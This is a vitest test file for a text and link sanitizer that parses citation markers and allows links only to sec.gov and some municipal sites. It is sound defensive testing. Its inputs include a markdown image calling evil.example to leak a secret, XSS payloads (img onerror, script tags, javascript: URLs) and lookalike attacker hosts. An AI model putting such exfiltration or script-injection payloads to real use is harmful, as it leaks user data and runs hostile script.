import { describe, expect, it } from "vitest";
import { cleanText, safeLink, segments } from "./sanitize";

describe("segments", () => {
  it("splits citations and warnings out of plain text", () => {
    expect(segments("Sales fell 31.0% [K2] on lower demand [C1]. ⚠")).toEqual([
      { kind: "text", value: "Sales fell 31.0% " },
      { kind: "cite", value: "K2" },
      { kind: "text", value: " on lower demand " },
      { kind: "cite", value: "C1" },
      { kind: "text", value: ". " },
      { kind: "warn", value: "⚠" },
    ]);
  });

  it("drops markdown images so no remote fetch can happen", () => {
    const t = "Revenue rose [C1]. ![x](https://evil.example/leak?d=secret)";
    expect(cleanText(t)).toBe("Revenue rose [C1]. ");
    expect(segments(t).some((s) => s.value.includes("evil"))).toBe(false);
  });

  it("keeps only the text of markdown links and strips HTML", () => {
    expect(cleanText("see [the filing](https://evil.example) <img src=x onerror=alert(1)>")).toBe(
      "see the filing ",
    );
    expect(cleanText("<script>alert(1)</script>ok")).toBe("alert(1)ok");
  });

  it("does not treat lookalike tokens as citations", () => {
    expect(segments("[X1] [C] [c1]").every((s) => s.kind === "text")).toBe(true);
  });

  it("handles empty input", () => {
    expect(segments(null)).toEqual([]);
  });
});

describe("safeLink", () => {
  it("allows https sec.gov and its subdomains", () => {
    expect(safeLink("https://www.sec.gov/Archives/edgar/data/1.htm")).toBe(
      "https://www.sec.gov/Archives/edgar/data/1.htm",
    );
  });
  it("allows the municipal sites (ADR 0064)", () => {
    expect(safeLink("https://www.burlington.ca/media/x/2023-fs.pdf")).toBe(
      "https://www.burlington.ca/media/x/2023-fs.pdf",
    );
    expect(safeLink("https://niagarafalls.ca/media/y.pdf")).toBe("https://niagarafalls.ca/media/y.pdf");
    expect(safeLink("https://burlington.ca.evil.example/x")).toBeNull();
    expect(safeLink("https://notoakville.ca/x")).toBeNull();
    expect(safeLink("http://www.oakville.ca/x")).toBeNull();
  });
  it("allows same-origin relative links", () => {
    expect(safeLink("/changes/3")).toBe("/changes/3");
  });
  it("rejects other hosts, http, lookalikes and script URLs", () => {
    expect(safeLink("https://evil.example/x")).toBeNull();
    expect(safeLink("http://www.sec.gov/x")).toBeNull();
    expect(safeLink("https://sec.gov.evil.example/x")).toBeNull();
    expect(safeLink("https://notsec.gov/x")).toBeNull();
    expect(safeLink("javascript:alert(1)")).toBeNull();
    expect(safeLink("//evil.example/x")).toBeNull();
  });
});
